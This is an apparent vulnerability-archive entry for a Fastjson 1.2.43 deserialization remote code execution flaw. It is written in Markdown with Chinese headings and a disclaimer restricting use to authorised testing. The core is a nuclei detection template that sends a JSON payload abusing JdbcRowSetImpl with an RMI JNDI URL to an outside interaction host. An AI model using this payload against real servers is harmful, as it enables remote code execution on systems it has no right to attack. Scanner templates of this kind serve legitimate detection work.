---
title: 'fastjson-1-2-43-rce: Fastjson 1.2.43 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: Fastjson
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-43-rce.yaml
biupoc_url: https://poc.biu.life/ti/bIMYQTNE7CjCq7k5adJXGE_gtevFs8_oO4qDJ8lnGOE4C1h_YAqh8EPcn9uiPJSZA3WflByxIaMnQscS21-TOW5BLnnZOqW7ecOZyF-01g
references:
- https://s4e.io/tools/fastjson-1-2-43-rce-vulnerability-detection-scanner
- https://gist.github.com/pikpikcu/6ea7504e0518fd419cca955d8c63cff1
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://github.com/ping-0day/templates/blob/main/fastjson-1-2-43-rce.yaml
- https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/
- https://nvd.nist.gov/vuln/detail/CVE-2022-25845
- https://www.sentinelone.com/vulnerability-database/cve-2022-25845/
---

# fastjson-1-2-43-rce: Fastjson 1.2.43 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bIMYQTNE7CjCq7k5adJXGE_gtevFs8_oO4qDJ8lnGOE4C1h_YAqh8EPcn9uiPJSZA3WflByxIaMnQscS21-TOW5BLnnZOqW7ecOZyF-01g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Fastjson
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fastjson 1.2.43 is susceptible to a deserialization remote code execution vulnerability.

## PoC

```yaml
id: fastjson-1-2-43-rce

info:
  name: Fastjson 1.2.43 - Remote Code Execution
  author: zh
  severity: critical
  description: Fastjson 1.2.43 is susceptible to a deserialization remote code execution vulnerability.
  reference:
    - https://github.com/tdtc7/qps/tree/4042cf76a969ccded5b30f0669f67c9e58d1cfd2/Fastjson
    - https://github.com/wyzxxz/fastjson_rce_tool
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77,CWE-502
  metadata:
    max-request: 1
  tags: fastjson,rce,deserialization,oast,vuln

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
           "@type":"com.sun.rowset.JdbcRowSetImpl",
           "dataSourceName":"rmi://{{interactsh-url}}/Exploit",
           "autoCommit":true
        }

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms DNS Interaction
        words:
          - "dns"

      - type: status
        negative: true
        status:
          - 200
# digest: 4a0a00473045022100f43dbb6e5d6d5c3015bc02cede7d1a2da38e8bb6a6a12c56d929d6a785153b19022043adb96edb42c435c71bca58caa94f854b5c5ea2eccccd7aeb285ae77113f9a5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fastjson-1-2-43-rce-fastjson-1-2-43-remote-code-execution.yaml`](../../pocs/2025/2025_fastjson-1-2-43-rce-fastjson-1-2-43-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-43-rce.yaml
- https://s4e.io/tools/fastjson-1-2-43-rce-vulnerability-detection-scanner
- https://gist.github.com/pikpikcu/6ea7504e0518fd419cca955d8c63cff1
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://github.com/ping-0day/templates/blob/main/fastjson-1-2-43-rce.yaml
- https://jfrog.com/blog/cve-2022-25845-analyzing-the-fastjson-auto-type-bypass-rce-vulnerability/
- https://nvd.nist.gov/vuln/detail/CVE-2022-25845
- https://www.sentinelone.com/vulnerability-database/cve-2022-25845/
